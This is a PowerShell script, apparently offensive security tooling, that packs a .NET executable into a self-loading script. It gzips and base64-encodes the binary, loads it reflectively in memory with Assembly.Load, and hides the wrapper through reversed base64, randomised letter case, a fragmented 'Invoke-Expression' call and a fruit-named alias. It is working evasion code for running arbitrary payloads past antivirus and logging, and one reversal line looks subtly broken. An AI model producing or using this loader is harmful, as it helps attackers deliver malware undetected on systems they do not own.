function Invoke-convert
{
[CmdletBinding()] param (
 
      [string] $infile
 
   )

#$outfile = $infile + ".base64.txt"
$a = $(Get-Location).Path + "\temp.gz"
$srcFileStream = New-Object System.IO.FileStream($infile,([IO.FileMode]::Open),([IO.FileAccess]::Read),([IO.FileShare]::Read))
$dstFileStream = New-Object System.IO.FileStream($a,([IO.FileMode]::Create),([IO.FileAccess]::Write),([IO.FileShare]::None))
$gzip = New-Object System.IO.Compression.GZipStream($dstFileStream,[System.IO.Compression.CompressionMode]::Compress)
$srcFileStream.CopyTo($gzip)
$gzip.Dispose()
$z = [System.IO.File]::ReadAllBytes($a)
$Base64String = [System.Convert]::ToBase64String($z)
#$Base64String | Out-File $outfile
$Global:b64 = $Base64String 
export   
}


function export
{
$text = "function Invoke-" + (Get-Item $infile).BaseName
$text += @'
{
    [CmdletBinding()]
    Param (
        [Parameter(Position = 0, Mandatory = $true)]
        [ValidateNotNullorEmpty()]
        [String]
        $Command
    )
    $a=New-Object IO.MemoryStream(,[Convert]::FromBAsE64String("
'@
$text += $b64
$text += @'
"))
    $decompressed = New-Object IO.Compression.GzipStream($a,[IO.Compression.CoMPressionMode]::DEComPress)
    $output = New-Object System.IO.MemoryStream
    $decompressed.CopyTo( $output )
    [byte[]] $byteOutArray = $output.ToArray()
    $RAS = [System.Reflection.Assembly]::Load($byteOutArray)

    $vars = New-Object System.Collections.Generic.List[System.Object]

    foreach ($args in $Command.Split(" "))
    {
        $vars.Add($args)
    }

    $passed = [string[]]$vars.ToArray()

    $BindingFlags= [Reflection.BindingFlags] "NonPublic,Static"
    $RAS.EntryPoint.Invoke($null,@(,$passed))}
'@
""

$enc = [system.Text.Encoding]::ASCII
$base64 = [Convert]::ToBase64String($enc.GetBytes($text) )
$base64 = $b64 = "`"$base64`""
$base64rev = $b64.ToCharArray() ; [array]::Reverse($base64rev) ; $best64 = -join $base64rev 
$content =  '$banana = '+ "$best64 ;"
$content = $content +'$apple = $banana.ToCharArray() ; [array]::Reverse($apple) ; $banana -join $apple 2>&1> $null ;'
$RandomCode = '$Strawberry = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String("$apple")) ;'
$RandomCode = ($RandomCode -split "" | %{if(@(0..1) | Get-Random){$_.toUpper()}else{$_.toLower()}}) -join "" 
$RandomIEX = (("iN"+"voK"+"e"+"-"+"eXP"+"re"+"sSi"+"oN" -split "(.{$(Get-Random(1..3))})" -ne "" | % { '"' + $_ + '"' + "+" }) -join "").toString().trimend("+")
$RandomCode = '$grape = ' + $RandomIEX + ' ; New-Alias -name peach -Value $grape -Force ;'  + $RandomCode +' peach $Strawberry ;'
$RandomCode = ($RandomCode -split "" | %{if(@(0..1) | Get-Random){$_.toUpper()}else{$_.toLower()}}) -join "" ; 
$content = $content + $RandomCode
Write-Host "[OK]" -ForegroundColor Green ;

$outfile = ".\Invoke-" + (Get-Item $infile).BaseName+".ps1"
$content | out-file $outfile
$scriptpath = "C:\Users\pentest\Desktop\Tools\EarlyLoader\IndirectSyscallVersion\Invoke-" + (Get-Item $infile).BaseName+".ps1"
rm $a
}